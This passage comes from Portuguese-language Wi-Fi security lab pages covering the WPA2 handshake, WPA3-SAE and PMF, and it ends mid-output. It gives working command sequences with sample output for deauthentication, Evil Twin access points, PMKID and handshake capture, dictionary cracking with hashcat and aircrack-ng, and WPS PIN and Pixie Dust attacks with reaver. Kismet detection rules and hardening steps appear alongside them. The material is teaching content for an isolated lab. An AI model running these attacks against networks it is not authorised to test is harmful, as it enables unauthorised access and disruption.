│    (AP verifica MIC, deriva mesma PTK)       │
│                                              │
│ ── M3: EAPOL (GTK encriptada + MIC) ──→    │
│    GTK encriptada com KEK                    │
│                                              │
│ ←── M4: EAPOL (ACK + MIC) ──────────────   │
│    Handshake concluído - tráfego inicia      │</span></code></pre>
    <h3>Observar handshake no Wireshark</h3>
    <pre><code><span class="cm"># Filtro para os 4 frames EAPOL</span>
eapol

<span class="cm"># Inspecionar MIC do M2 - campo crítico para crack offline</span>
<span class="cm"># Expandir: EAPOL → Key Information → Key MIC</span>

<span class="cm"># Verificar se handshake completo (4 mensagens)</span>
tshark -r captura.pcap -Y "eapol" -T fields   -e frame.number -e eapol.keydes.key_info | wc -l
<span class="cs">4   ← 4 mensagens EAPOL capturadas</span></code></pre>
</section>

<section id="wpa3">
<h2>4. WPA3 - SAE e Dragonfly Key Exchange</h2>
<p>O WPA3-Personal substitui o handshake PSK pelo protocolo <strong>SAE (Simultaneous Authentication of Equals)</strong>, baseado no Dragonfly Key Exchange. O SAE provê <strong>Perfect Forward Secrecy</strong>: mesmo com a senha, não é possível decriptar capturas antigas.</p>
    <h3>Diferenças fundamentais WPA2 vs WPA3</h3>
    <div class="table-wrap"><table>
      <tr><th>Aspecto</th><th>WPA2-PSK</th><th>WPA3-SAE</th></tr>
      <tr><td>Autenticação</td><td>Baseada em PMK derivada da senha</td><td>Prova de conhecimento zero (DH + senha)</td></tr>
      <tr><td>Forward Secrecy</td><td>Não - captura + senha = decriptação total</td><td>Sim - chave de sessão não derivável da senha</td></tr>
      <tr><td>Offline crack</td><td>Possível com handshake + dicionário</td><td>Inviável - SAE protege contra ataques offline</td></tr>
      <tr><td>PMF</td><td>Opcional (desde 802.11w-2009)</td><td>Obrigatório</td></tr>
      <tr><td>Transition Mode</td><td>-</td><td>WPA3-SAE/WPA2 simultâneo para compatibilidade</td></tr>
    </table></div>
    <h3>Verificar WPA3 em captura</h3>
    <pre><code><span class="cm"># Identificar APs com WPA3 (AKM Suite = SAE)</span>
tshark -r captura.pcap -Y "wlan.fc.type_subtype==8"   -T fields -e wlan.ssid -e wlan.rsn.akms.type | grep -E "^.+\\s+8$"

<span class="cm"># AKM type 8 = SAE (WPA3-Personal)
# AKM type 2 = PSK (WPA2-Personal)
# AKM type 1 = 802.1X (Enterprise)</span>

<span class="cm"># Verificar se PMF está obrigatório no AP</span>
<span class="cm"># Campo RSN Capabilities: bit 6 (MFPR) = 1 → obrigatório</span>
tshark -r captura.pcap -Y "wlan.fc.type_subtype==8"   -T fields -e wlan.ssid -e wlan.rsn.capabilities.mfpr

<span class="cs">LabNet3    1    ← PMF obrigatório (WPA3)</span>
<span class="cs">LabNet2    0    ← PMF opcional (WPA2)</span></code></pre>
</section>

<section id="pmf">
<h2>5. PMF - Protected Management Frames (802.11w)</h2>
<p>O PMF protege frames de gerenciamento (Deauthentication, Disassociation) contra falsificação. Sem PMF, qualquer um pode enviar frames de desautenticação forjados - base dos ataques DeAuth.</p>
    <pre><code><span class="cm"># Verificar suporte a PMF no adaptador</span>
iw list | grep -A5 "Device supports"
<span class="cs">Device supports: AP, station, IBSS, monitor, P2P-GO, P2P-client
                 HT, VHT, MFP (802.11w)</span>

<span class="cm"># Ativar PMF no hostapd (Access Point)</span>
<span class="cm"># /etc/hostapd/hostapd.conf</span>
<span class="cv">ieee80211w=2</span>   <span class="cm"># 0=desabilitado 1=opcional 2=obrigatório</span>

<span class="cm"># Efeito do PMF sobre o ataque DeAuth</span>
<span class="cm"># Sem PMF: aireplay-ng -0 5 ... → cliente desconecta imediatamente</span>
<span class="cm"># Com PMF: aireplay-ng -0 5 ... → cliente ignora o frame falsificado</span>
<span class="cw">send_deauth: error: No response from AP - PMF ativo, ataque bloqueado</span></code></pre>
</section>

<section id="pmkid">
<h2>6. Ataque PMKID - captura sem cliente associado</h2>
<p>O PMKID é um identificador derivado da PMK presente no frame EAPOL M1. Diferente do 4-Way Handshake, ele pode ser capturado <strong>sem aguardar nenhum cliente se conectar</strong>, enviando apenas um Request de associação ao AP.</p>
    <pre><code><span class="cm"># Instalação do hcxdumptool e hcxtools</span>
apt install -y hcxdumptool hcxtools hashcat

<span class="cm"># Capturar PMKID - solicita associação ao AP (ativo, envia 1 frame)</span>
hcxdumptool -i wlan0mon -o pmkid.pcapng   --enable_status=1 --filterlist_ap=bssid.txt

<span class="cm"># Converter para formato hashcat</span>
hcxpcapngtool -o hash.hc22000 pmkid.pcapng

<span class="cm"># Verificar hash capturado</span>
cat hash.hc22000
<span class="cs">WPA*02*4d4fe7aac3a2...ef12*aabbcc112233*ddeeff001122*4c6162574946692d4c6162:...</span>

<span class="cm"># Crackear com hashcat + dicionário</span>
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt
<span class="cs">4d4fe7aac3a2...ef12:ddeeff001122:aabbcc112233:LabWifi:senha123</span>

<span class="cm"># PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP_MAC || STA_MAC)</span>
<span class="cm"># Derivado da PMK → vulnerável se a senha estiver em wordlist</span></code></pre>

    <h3>Mitigação do ataque PMKID</h3>
    <ul class="check">
      <li><span class="ok">✓</span><span>Usar senha com <strong>16+ caracteres</strong> gerados aleatoriamente - torna o dicionário inviável</span></li>
      <li><span class="ok">✓</span><span>Migrar para <strong>WPA3-SAE</strong> - o SAE não usa PMK derivada da senha diretamente</span></li>
      <li><span class="ok">✓</span><span>Habilitar <strong>PMF obrigatório</strong> (ieee80211w=2) para proteção adicional</span></li>
    </ul>
</section>

<section id="atividades">
<h2>7. Atividades avaliativas</h2>
<ul class="check">
      <li><span class="ok">①</span><span>Configure o AP de laboratório com WPA2-CCMP. Capture o handshake de 4 vias no Wireshark e identifique cada um dos 4 frames EAPOL, descrevendo o conteúdo de ANonce, SNonce e MIC.</span></li>
      <li><span class="ok">②</span><span>Use tshark para extrair o tipo de AKM Suite de todos os APs capturados. Classifique-os por protocolo (WEP, WPA, WPA2-PSK, WPA2-Enterprise, WPA3-SAE).</span></li>
      <li><span class="ok">③</span><span>Explique com suas palavras por que o WPA3-SAE elimina o ataque de crack offline de handshake. O que é Perfect Forward Secrecy e como o Dragonfly o implementa?</span></li>
      <li><span class="ok">④</span><span>Execute o ataque PMKID com hcxdumptool no AP de laboratório (WPA2). Converta para hc22000 e tente recuperar a senha com o wordlist rockyou.txt. Documente o tempo de recuperação.</span></li>
      <li><span class="ok">⑤</span><span>Configure o AP com PMF obrigatório (ieee80211w=2). Tente executar um ataque de desautenticação e documente o resultado. Compare com o comportamento sem PMF.</span></li>
    </ul>
    <div class="link-grid">
      <div class="link-card">
        <div class="lc-label">Lab Anterior</div>
        <div class="lc-title">Lab 02 - Captura Wireshark</div>
        <div class="lc-desc">Captura e análise de frames 802.11 e EAPOL.</div>
        <a class="lc-link" href="lab02-captura.html">← Voltar</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Próximo Lab</div>
        <div class="lc-title">Lab 04 - Ataques e Defesa</div>
        <div class="lc-desc">DeAuth, Evil Twin, WPS e contramedidas práticas.</div>
        <a class="lc-link" href="lab04-ataques.html">Avançar →</a>
      </div>
      <div class="link-card">
        <div class="lc-label">RFC</div>
        <div class="lc-title">IEEE 802.11i (WPA2)</div>
        <div class="lc-desc">Especificação do amendment de segurança RSN/WPA2.</div>
        <a class="lc-link" href="https://standards.ieee.org/ieee/802.11i/3127/" target="_blank">ieee.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Índice</div>
        <div class="lc-title">Todos os laboratórios</div>
        <div class="lc-desc">Retornar à página inicial da série.</div>
        <a class="lc-link" href="index.html">← Índice</a>
      </div>
    </div>
</section>
`,lab04:`<section id="objetivo">
<h2>1. Objetivo e ambiente do laboratório</h2>
<p>Este laboratório demonstra ataques a redes Wi-Fi em um ambiente <strong>completamente isolado</strong>. O AP de laboratório não deve ter conectividade com a Internet nem com redes institucionais. Clientes são notebooks ou smartphones exclusivos para o laboratório.</p>
    <h3>Topologia do ambiente</h3>
    <div class="table-wrap"><table>
      <tr><th>Componente</th><th>Configuração</th><th>Papel</th></tr>
      <tr><td>Access Point de laboratório</td><td>Mercusys MR30G / TP-Link Archer C6</td><td>Alvo dos testes - rede isolada sem Internet</td></tr>
      <tr><td>Máquina do atacante</td><td>Kali Linux + adaptador Alfa AWUS036ACH</td><td>Executa as ferramentas de auditoria</td></tr>
      <tr><td>Cliente legítimo</td><td>Smartphone Android / notebook</td><td>Simula usuário conectado ao AP</td></tr>
      <tr><td>SSID de laboratório</td><td>Lab-WiFi-Seguro / senha: LabSenha2024!</td><td>Rede de teste com credenciais conhecidas</td></tr>
    </table></div>
    <div class="aviso" style="margin-top:1rem">Antes de iniciar: confirme que o AP não tem rota para a Internet. Use um switch/roteador separado e uma faixa de IP dedicada (ex.: 192.168.99.0/24).</div>
</section>

<section id="deauth">
<h2>2. Ataque DeAuth - Desautenticação</h2>
<p>O ataque de desautenticação explora o fato de que, sem PMF (802.11w), frames de gerenciamento não são autenticados. Um atacante pode enviar frames Deauthentication forjados com o endereço MAC do AP, forçando a desconexão de clientes.</p>
    <h3>Mecanismo do ataque</h3>
    <div class="flow">
      <div class="flow-step">Capturar BSSID e MAC do cliente</div>
      <div class="flow-arr">→</div>
      <div class="flow-step">Forjar frame DeAuth (src=AP)</div>
      <div class="flow-arr">→</div>
      <div class="flow-step">Injetar no canal do AP</div>
      <div class="flow-arr">→</div>
      <div class="flow-step">Cliente desconecta</div>
      <div class="flow-arr">→</div>
      <div class="flow-step">Capturar handshake na reconexão</div>
    </div>
    <h3>Execução no ambiente de laboratório</h3>
    <pre><code><span class="cm"># Passo 1: identificar AP e cliente com airodump-ng</span>
airodump-ng wlan0mon -c 6 --bssid AA:BB:CC:11:22:33

<span class="cs"> BSSID              CH  ENC   ESSID
 AA:BB:CC:11:22:33   6  WPA2  Lab-WiFi-Seguro

 STATION            PWR  ESSID
 DD:EE:FF:00:11:22  -48  Lab-WiFi-Seguro  ← cliente conectado</span>

<span class="cm"># Passo 2: capturar handshake em segundo terminal</span>
airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w handshake wlan0mon

<span class="cm"># Passo 3: enviar 5 frames de DeAuth</span>
aireplay-ng -0 5   -a AA:BB:CC:11:22:33   -c DD:EE:FF:00:11:22   wlan0mon

<span class="cw">Sending 5 directed DeAuth frames...
DeAuth frame 1/5 sent
DeAuth frame 2/5 sent
DeAuth frame 3/5 sent</span>
<span class="cs">WPA handshake: AA:BB:CC:11:22:33  ← handshake capturado na reconexão</span>

<span class="cm"># DeAuth broadcast (desconecta TODOS os clientes)</span>
aireplay-ng -0 5 -a AA:BB:CC:11:22:33 wlan0mon</code></pre>
    <h3>Detectar DeAuth com Kismet</h3>
    <pre><code><span class="cm"># O alerta DEAUTHFLOOD já vem ligado no Kismet (/etc/kismet/kismet_alerts.conf)</span>
kismet -c wlan0

<span class="cw">[ALERT] DEAUTHFLOOD: 5 DeAuth frames em 1s - possível ataque</span>

<span class="cm"># Via Wireshark - filtrar frames DeAuth</span>
wlan.fc.type_subtype == 12

<span class="cm"># Contar DeAuth por origem</span>
tshark -r captura.pcap -Y "wlan.fc.type_subtype==12"   -T fields -e wlan.sa | sort | uniq -c | sort -rn</code></pre>
    <h3>Contramedida: PMF (802.11w)</h3>
    <pre><code><span class="cm"># /etc/hostapd/hostapd.conf - habilitar PMF obrigatório</span>
<span class="cv">ieee80211w=2</span>   <span class="cm"># 2 = obrigatório (Management Frame Protection Required)</span>

<span class="cs"># Resultado com PMF ativo:</span>
aireplay-ng -0 5 -a AA:BB:CC:11:22:33 -c DD:EE:FF:00:11:22 wlan0mon
<span class="cw">Error: send_deauth - No response. PMF ativo: ataque ineficaz.</span></code></pre>
</section>

<section id="eviltwin">
<h2>3. Evil Twin - Rogue AP</h2>
<p>O ataque Evil Twin cria um AP falso com o mesmo SSID do AP legítimo, em geral com sinal mais forte. O objetivo é fazer o cliente se conectar ao AP falso, permitindo interceptação do tráfego (MITM).</p>
    <h3>Criação de AP falso com hostapd</h3>
    <pre><code><span class="cm"># Criar arquivo de configuração do AP falso</span>
cat &gt; /tmp/evil_twin.conf &lt;&lt; 'EOF'
interface=wlan1
driver=nl80211
ssid=Lab-WiFi-Seguro
channel=6
hw_mode=g
auth_algs=1
ignore_broadcast_ssid=0
EOF

<span class="cm"># Iniciar AP falso (requer segundo adaptador wlan1)</span>
hostapd /tmp/evil_twin.conf

<span class="cs">[hostapd] AP "Lab-WiFi-Seguro" iniciado no canal 6
[hostapd] Aguardando conexões de clientes...</span>

<span class="cm"># Observar clientes que se conectam ao AP falso</span>
tail -f /var/log/hostapd.log</code></pre>
    <h3>Detecção de Evil Twin</h3>
    <pre><code><span class="cm"># Regra em /etc/kismet/kismet_site.conf: qual MAC pode anunciar este SSID</span>
apspoof=Lab:ssid="Lab-WiFi-Seguro",validmacs="AA:BB:CC:11:22:33"

<span class="cm"># Com a regra, o Kismet alerta quando outro BSSID usa o mesmo nome</span>
kismet -c wlan0

<span class="cw">[ALERT] APSPOOF: SSID "Lab-WiFi-Seguro" visto com BSSID diferente!
        BSSID legítimo:  AA:BB:CC:11:22:33
        BSSID suspeito:  FF:EE:DD:CC:BB:AA ← possível Evil Twin</span>

<span class="cm"># Via airodump-ng: dois APs com mesmo SSID</span>
<span class="cs"> BSSID              CH  ENC   ESSID
 AA:BB:CC:11:22:33   6  WPA2  Lab-WiFi-Seguro  ← legítimo
 FF:EE:DD:CC:BB:AA   6  OPN   Lab-WiFi-Seguro  ← FALSO (sem senha)</span></code></pre>
</section>

<section id="handshake">
<h2>4. Captura forçada de handshake WPA2</h2>
<pre><code><span class="cm"># Fluxo completo: captura + DeAuth + crack</span>

<span class="cm"># Terminal 1: capturar handshake</span>
airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w handshake wlan0mon

<span class="cm"># Terminal 2: forçar reconexão do cliente</span>
aireplay-ng -0 3 -a AA:BB:CC:11:22:33 -c DD:EE:FF:00:11:22 wlan0mon
<span class="cs">WPA handshake: AA:BB:CC:11:22:33  ← confirmado em Terminal 1</span>

<span class="cm"># Verificar handshake capturado</span>
aircrack-ng handshake-01.cap
<span class="cs">  #  BSSID              ESSID                  ENC  Handshake
  1  AA:BB:CC:11:22:33  Lab-WiFi-Seguro        WPA  1 handshake</span>

<span class="cm"># Tentar crack com dicionário (senha do lab é conhecida)</span>
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap
<span class="cw">Testando 14.341.564 chaves...</span>
<span class="cs">KEY FOUND! [ LabSenha2024! ]
Tempo: 8m 12s  |  Velocidade: 28.921 chaves/s</span>

<span class="cm"># Alternativa mais rápida: hashcat com GPU</span>
hcxpcapngtool -o hash.hc22000 handshake-01.cap
hashcat -m 22000 hash.hc22000 rockyou.txt
<span class="cs">Session: Cracked - Velocidade: 2.1 MH/s (RTX 3080)</span></code></pre>
</section>

<section id="wps">
<h2>5. Ataque ao WPS PIN</h2>
<p>O WPS (Wi-Fi Protected Setup) permite configuração simplificada via PIN de 8 dígitos. A vulnerabilidade de design divide a verificação em duas metades de 4 dígitos, reduzindo o espaço de busca de 10<sup>8</sup> para 10<sup>4</sup> + 10<sup>3</sup> = 11.000 tentativas.</p>
    <pre><code><span class="cm"># Verificar APs com WPS habilitado</span>
wash -i wlan0mon --ignore-fcs

<span class="cs"> BSSID              Ch  dBm  WPS  Lck  ESSID
 AA:BB:CC:11:22:33   6  -55  2.0  No   Lab-WiFi-Seguro  ← vulnerável</span>

<span class="cm"># Ataque brute-force do PIN (lento, ~2-10h)</span>
reaver -i wlan0mon -b AA:BB:CC:11:22:33 -vv --delay 1

<span class="cs">[+] Tentando PIN 12345670...
[+] Tentando PIN 00005678...</span>
<span class="cw">[!] Rate limiting detectado - delay aumentado para 5s</span>
<span class="cs">[+] WPS PIN: '87654321'
[+] WPA PSK: 'LabSenha2024!'</span>

<span class="cm"># Pixie Dust - exploração offline de chips vulneráveis (segundos)</span>
reaver -i wlan0mon -b AA:BB:CC:11:22:33 -vv -K 1

<span class="cs">[Pixie-Dust] Nonces capturados - calculando chave offline...
[Pixie-Dust] PIN recuperado em 38 segundos!</span>

<span class="cm"># Contramedida imediata: desabilitar WPS no painel do roteador</span></code></pre>
    <h3>Comparativo dos métodos de ataque ao WPS</h3>
    <div class="table-wrap"><table>
      <tr><th>Método</th><th>Tempo</th><th>Condição</th><th>Contramedida</th></tr>
      <tr><td>Brute-force PIN</td><td>2-10 horas</td><td>WPS ativo, sem lockout</td><td>Lockout após 3 tentativas + desabilitar WPS</td></tr>
      <tr><td>Pixie Dust</td><td>Segundos</td><td>Chip Ralink/Broadcom vulnerável</td><td>Atualizar firmware ou desabilitar WPS</td></tr>
      <tr><td>PIN estático (padrão)</td><td>Minutos</td><td>PIN padrão do fabricante em uso</td><td>Desabilitar WPS - não existe outra solução eficaz</td></tr>
    </table></div>
</section>

<section id="contramedidas">
<h2>6. Contramedidas e hardening</h2>
<ul class="check">
      <li><span class="ok">✓</span><span><strong>Desabilitar WPS</strong> completamente no painel de administração do roteador - a única contramedida eficaz.</span></li>
      <li><span class="ok">✓</span><span>Habilitar <strong>PMF obrigatório</strong> (ieee80211w=2) - elimina o ataque de DeAuth e protege frames de gerenciamento.</span></li>
      <li><span class="ok">✓</span><span>Migrar para <strong>WPA3-SAE</strong> - elimina o crack offline de handshake e o ataque PMKID.</span></li>
      <li><span class="ok">✓</span><span>Usar senha Wi-Fi com <strong>20+ caracteres</strong> aleatórios - torna o dicionário e brute-force computacionalmente inviáveis.</span></li>
      <li><span class="ok">✓</span><span>Monitorar com <strong>Kismet como IDS</strong> - detecta DeAuth flood, Evil Twin e clientes não autorizados em tempo real.</span></li>
      <li><span class="ok">✓</span><span>Atualizar <strong>firmware do roteador</strong> regularmente - corrige vulnerabilidades conhecidas no WPS e outros subsistemas.</span></li>
      <li><span class="nao">✗</span><span>Não confiar em <strong>ocultação de SSID</strong> como segurança - o SSID aparece em probe requests e nas respostas de associação.</span></li>
      <li><span class="nao">✗</span><span>Não usar <strong>MAC filtering</strong> como única proteção - MACs podem ser facilmente falsificados após observação passiva.</span></li>
    </ul>
    <h3>Gerar senha forte para o AP</h3>
    <pre><code><span class="cm"># Gerar senha de 24 caracteres aleatórios</span>
openssl rand -base64 24
<span class="cs">K9mXpQ2vRw7nLsYdFhJcUbE4==</span>

tr -dc 'A-Za-z0-9!@#$%^&*' &lt; /dev/urandom | head -c 24; echo
<span class="cs">mK8!xR2@qP5#wL9%cD7^</span></code></pre>
</section>

<section id="atividades">
<h2>7. Atividades avaliativas</h2>
<ul class="check">
      <li><span class="ok">①</span><span>Execute o ataque DeAuth no AP de laboratório (sem PMF). Capture o handshake WPA2 e confirme sua integridade com aircrack-ng. Documente o tempo entre o DeAuth e a captura do handshake.</span></li>
      <li><span class="ok">②</span><span>Habilite PMF obrigatório no AP (ieee80211w=2). Repita o ataque DeAuth e documente o resultado. Compare com o comportamento sem PMF e explique o motivo da diferença.</span></li>
      <li><span class="ok">③</span><span>Verifique se o AP de laboratório tem WPS habilitado com wash. Se sim, execute o Pixie Dust com reaver e documente: tempo de execução, PIN obtido e PSK recuperada.</span></li>
      <li><span class="ok">④</span><span>Configure o Kismet como IDS e execute todos os ataques do laboratório. Verifique quais alertas foram gerados, o tempo de detecção e a precisão dos alertas.</span></li>
      <li><span class="ok">⑤</span><span>Elabore um relatório de pentest simulado com: sumário executivo, vetores explorados, impacto de cada ataque e plano de remediação priorizado por criticidade.</span></li>
    </ul>
    <div class="link-grid">
      <div class="link-card">
        <div class="lc-label">Lab Anterior</div>
        <div class="lc-title">Lab 03 - Protocolos WPA2/3</div>
        <div class="lc-desc">Análise do 4-Way Handshake, SAE e PMKID.</div>
        <a class="lc-link" href="lab03-protocolos.html">← Voltar</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Próximo Lab</div>
        <div class="lc-title">Lab 05 - Ferramentas</div>
        <div class="lc-desc">Referência completa: Kismet, Aircrack-ng, Reaver e Wifite.</div>
        <a class="lc-link" href="lab05-ferramentas.html">Avançar →</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Norma</div>
        <div class="lc-title">IEEE 802.11-2020 - PMF</div>
        <div class="lc-desc">Protected Management Frames, originalmente a emenda 802.11w (2009).</div>
        <a class="lc-link" href="https://standards.ieee.org/ieee/802.11/7028/" target="_blank">ieee.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Índice</div>
        <div class="lc-title">Todos os laboratórios</div>
        <div class="lc-desc">Retornar à página inicial da série de laboratórios.</div>
        <a class="lc-link" href="index.html">← Índice</a>
      </div>
    </div>
</section>
`,lab05:`<section id="setup">
<h2>1. Configuração do ambiente</h2>
<p>
      O laboratório utiliza <strong>Kali Linux ou Parrot OS Security</strong>, ambientes amplamente usados em auditoria de segurança e forense digital. Em ambos os casos, valide a disponibilidade das ferramentas e mantenha o sistema atualizado.
      O adaptador wireless USB deve suportar <strong>Monitor Mode</strong> e <strong>Packet Injection</strong>
      - requisitos obrigatórios para captura ativa e passiva.
    </p>

    <h3>Hardware recomendado</h3>
    <div class="table-wrap">
      <table>
        <tr><th>Componente</th><th>Recomendação</th><th>Observação</th></tr>
        <tr><td>Distribuição Linux</td><td><a href="https://www.kali.org/" target="_blank" rel="noreferrer">Kali Linux</a> • <a href="https://parrotsec.org/" target="_blank" rel="noreferrer">Parrot OS Security</a></td><td>Use sempre ambiente controlado, atualizado e autorizado.</td></tr>
        <tr><td>RTL8812AU - Realtek</td><td>ALFA AWUS036ACH</td><td>Dual-band 2.4 GHz / 5 GHz; muito usado em auditorias pela estabilidade em modo monitor e injeção de pacotes.</td></tr>
        <tr><td>MT7612U - MediaTek</td><td>ALFA AWUS036ACM ou Comfast CF-WU785AC</td><td>Boa compatibilidade nativa em kernels Linux recentes; opção moderna e estável.</td></tr>
        <tr><td>AR9271 - Atheros</td><td>TP-Link TL-WN722N versão 1 ou adaptadores genéricos AR9271</td><td>Chipset clássico e muito estável; limitado à banda de 2.4 GHz.</td></tr>
        <tr><td>RT3070 - Ralink</td><td>ALFA AWUS036NH ou compatíveis</td><td>Opção clássica 2.4 GHz, geralmente plug-and-play em várias distribuições Linux.</td></tr>
      </table>
    </div>



    <h3>Access point de baixo custo e clientes legítimos</h3>
    <p>
      Para simular conexões reais de usuários, utilize um roteador doméstico configurado como <strong>access point isolado</strong>, sem conexão com redes institucionais ou de terceiros.
      A recomendação de baixo custo para laboratório é um equipamento <strong>dual-band AC1200</strong>, pois permite testar cenários em 2.4 GHz e 5 GHz com WPA2/WPA3 quando disponível.
    </p>
    <div class="table-wrap">
      <table>
        <tr><th>Item</th><th>Recomendação</th><th>Uso no laboratório</th></tr>
        <tr><td>Access point de baixo custo</td><td>Mercusys MR30G AC1200 ou TP-Link Archer C6/AC1200</td><td>Criar SSID de laboratório, testar 2.4 GHz e 5 GHz, validar WPA2/WPA3 quando disponível e manter o ambiente isolado.</td></tr>
        <tr><td>Cliente legítimo 1</td><td>Smartphone Android ou iPhone</td><td>Simular usuário móvel conectado ao SSID do laboratório, gerar tráfego comum e observar associação, sinal e roaming.</td></tr>
        <tr><td>Cliente legítimo 2</td><td>Notebook Windows, Linux ou macOS</td><td>Simular usuário corporativo, executar navegação controlada, ping para o gateway e transferência de arquivo local.</td></tr>
        <tr><td>Configuração inicial sugerida</td><td>SSID: Lab-WiFi-Seguro; WPA2-AES ou WPA3-Personal; senha forte; rede sem dados reais</td><td>Ambiente educacional reproduzível, seguro e adequado para observação defensiva e testes autorizados.</td></tr>
      </table>
    </div>
    <div class="aviso" style="margin-top:1rem">
      Para preservar a segurança do laboratório, use um access point dedicado, com SSID próprio, senha exclusiva e sem equipamentos pessoais sensíveis conectados.
      Smartphones e notebooks devem atuar apenas como <strong>clientes legítimos de teste</strong>, gerando tráfego benigno para análise.
    </div>


        <h3>Verificar suporte a monitor mode</h3>
    <pre><code><span class="cm"># Listar modos suportados pelo adaptador</span>
iw list | grep -A 10 "Supported interface modes"

<span class="cs">Supported interface modes:
 * managed
 * AP
 * monitor          ← obrigatório para captura passiva
 * P2P-client</span></code></pre>

    <h3>Instalar ferramentas</h3>
    <pre><code>apt update && apt install -y kismet aircrack-ng reaver wifite hcxtools hashcat

<span class="cs">✓ kismet instalado
✓ aircrack-ng instalado
✓ reaver instalado
✓ wifite instalado
✓ hcxtools instalado   <span class="cm"># conversão de hashes para hashcat</span>
✓ hashcat instalado    <span class="cm"># cracking acelerado por GPU</span></span></code></pre>

    <h3>Identificar a interface wireless</h3>
    <pre><code>ip link show | grep -i wlan
<span class="cs">3: wlan0: &lt;BROADCAST,MULTICAST&gt; mtu 1500 state DOWN</span>

iwconfig wlan0
<span class="cs">wlan0   IEEE 802.11  ESSID:off/any
        Mode:Managed  Frequency:2.412 GHz  Tx-Power=20 dBm</span></code></pre>

    <div class="badge-row" style="margin-top:1rem">
      <span class="badge badge-gray">root obrigatório</span>
      <span class="badge badge-blue">chipsets RTL8812AU · MT7612U · AR9271 · RT3070</span>
      <span class="badge badge-red">somente rede própria ou autorizada</span>
    </div>
</section>

<section id="kismet">
<h2>2. Kismet - reconhecimento passivo</h2>
<p>
      Kismet é um sniffer e IDS wireless que opera em modo <strong>exclusivamente passivo</strong>:
      não transmite pacotes, apenas captura o tráfego presente no ar. Por isso, é ideal para
      mapeamento de redes sem ser detectado por sistemas de monitoramento.
    </p>

    <h3>Iniciar o Kismet</h3>
    <pre><code><span class="cm"># Iniciar com interface wlan0</span>
kismet -c wlan0

<span class="cs">[INFO] Launched kismet server
[INFO] Web UI disponível → http://localhost:2501
[INFO] Capturando em wlan0

[FOUND] AP: HomeNet_5G    BSSID: AA:BB:CC:11:22:33  Ch:6   WPA2  -62dBm
[FOUND] AP: LabRouter     BSSID: AA:BB:CC:44:55:66  Ch:36  WPA3  -55dBm</span>
<span class="cw">[WARN]  AP: OLD_NETWORK   BSSID: AA:BB:CC:77:88:99  Ch:1   WEP   -78dBm ← VULNERÁVEL</span></code></pre>

    <h3>Exportar dados para análise</h3>
    <pre><code><span class="cm"># Converter captura Kismet para PCAP (análise no Wireshark)</span>
kismetdb_to_pcap --in kismet.kismet --out captura.pcapng

<span class="cs">✓ captura.pcapng exportado (1.2 MB, 4832 frames)
✓ redes.csv exportado (23 APs, 47 clientes)</span></code></pre>

    <h3>Identificar probe requests</h3>
    <p>
      Dispositivos sem fio transmitem <em>probe requests</em> buscando redes salvas anteriormente.
      Esse tráfego revela histórico de conexões do usuário e pode ser explorado em ataques de
      engenharia social ou rogue AP.
    </p>
    <pre><code><span class="cm"># Extrair os dispositivos do log e listar os SSIDs procurados por cada um</span>
kismetdb_dump_devices --in kismet.kismet --out dispositivos.json
python3 -c "
import json
def ssids(x):
    if isinstance(x,dict):
        if x.get('dot11.probedssid.ssid'): yield x['dot11.probedssid.ssid']
        for v in x.values(): yield from ssids(v)
    elif isinstance(x,list):
        for v in x: yield from ssids(v)
for d in json.load(open('dispositivos.json')):
    for s in sorted(set(ssids(d))): print('Device',d['kismet.device.base.macaddr'],' → ',s)
"

<span class="cs">Device AA:11:22:33:44:55  →  "CasaAntiga_WiFi"
Device BB:66:77:88:99:00  →  "HotelABC_Guest"</span></code></pre>

    <h3>Kismet como IDS na própria rede</h3>
    <pre><code><span class="cm"># Em /etc/kismet/kismet_site.conf: flood de desautenticação e rogue AP</span>
alert=DEAUTHFLOOD,5/min,2/sec
apspoof=Lab:ssid="Lab-WiFi-Seguro",validmacs="AA:BB:CC:11:22:33"

<span class="cm"># Iniciar o Kismet já com esses alertas</span>
kismet -c wlan0

<span class="cw">[ALERT] DEAUTHFLOOD: possível ataque de desautenticação detectado!
        Origem: AA:BB:CC:11:22:33 → 5 frames em 1 segundo</span></code></pre>

    <div class="badge-row" style="margin-top:1rem">
      <span class="badge badge-green">passivo - stealth total</span>
      <span class="badge badge-blue">detecta WEP / WPA / WPA2 / WPA3</span>
      <span class="badge badge-blue">mapeia clientes e APs</span>
    </div>
</section>

<section id="aircrack">
<h2>3. Aircrack-ng - captura e análise</h2>
<p>
      O conjunto Aircrack-ng é a suite mais completa para auditoria de redes Wi-Fi.
      Cada ferramenta da suite cobre uma etapa do processo de análise.
    </p>

    <div class="flow">
      <div class="flow-step">airmon-ng</div><div class="flow-arr">→</div>
      <div class="flow-step">airodump-ng</div><div class="flow-arr">→</div>
      <div class="flow-step">aireplay-ng</div><div class="flow-arr">→</div>
      <div class="flow-step">aircrack-ng</div>
    </div>

    <div class="table-wrap">
      <table>
        <tr><th>Ferramenta</th><th>Função</th></tr>
        <tr><td><code>airmon-ng</code></td><td>Ativar e gerenciar o modo monitor na interface</td></tr>
        <tr><td><code>airodump-ng</code></td><td>Capturar pacotes e listar redes e clientes</td></tr>
        <tr><td><code>aireplay-ng</code></td><td>Injetar pacotes (DeAuth, ARP replay etc.)</td></tr>
        <tr><td><code>aircrack-ng</code></td><td>Analisar capturas e tentar recuperar a chave</td></tr>
      </table>
    </div>

    <h3><span class="num-item">1</span>Ativar monitor mode</h3>
    <pre><code><span class="cm"># Encerrar processos que conflitam com o monitor mode</span>
airmon-ng check kill

<span class="cm"># Ativar monitor mode na interface wlan0</span>
airmon-ng start wlan0

<span class="cs">✓ Processos encerrados: NetworkManager, wpa_supplicant
✓ Interface de monitor criada: wlan0mon</span></code></pre>

    <h3><span class="num-item">2</span>Escanear redes</h3>
    <pre><code><span class="cm"># Escanear bandas 2.4 GHz e 5 GHz e salvar captura</span>
airodump-ng wlan0mon --band abg -w captura --output-format pcap

<span class="cm"> BSSID              CH  PWR  ENC    ESSID</span>
<span class="cs"> AA:BB:CC:11:22:33   6  -62  WPA2   TargetNetwork
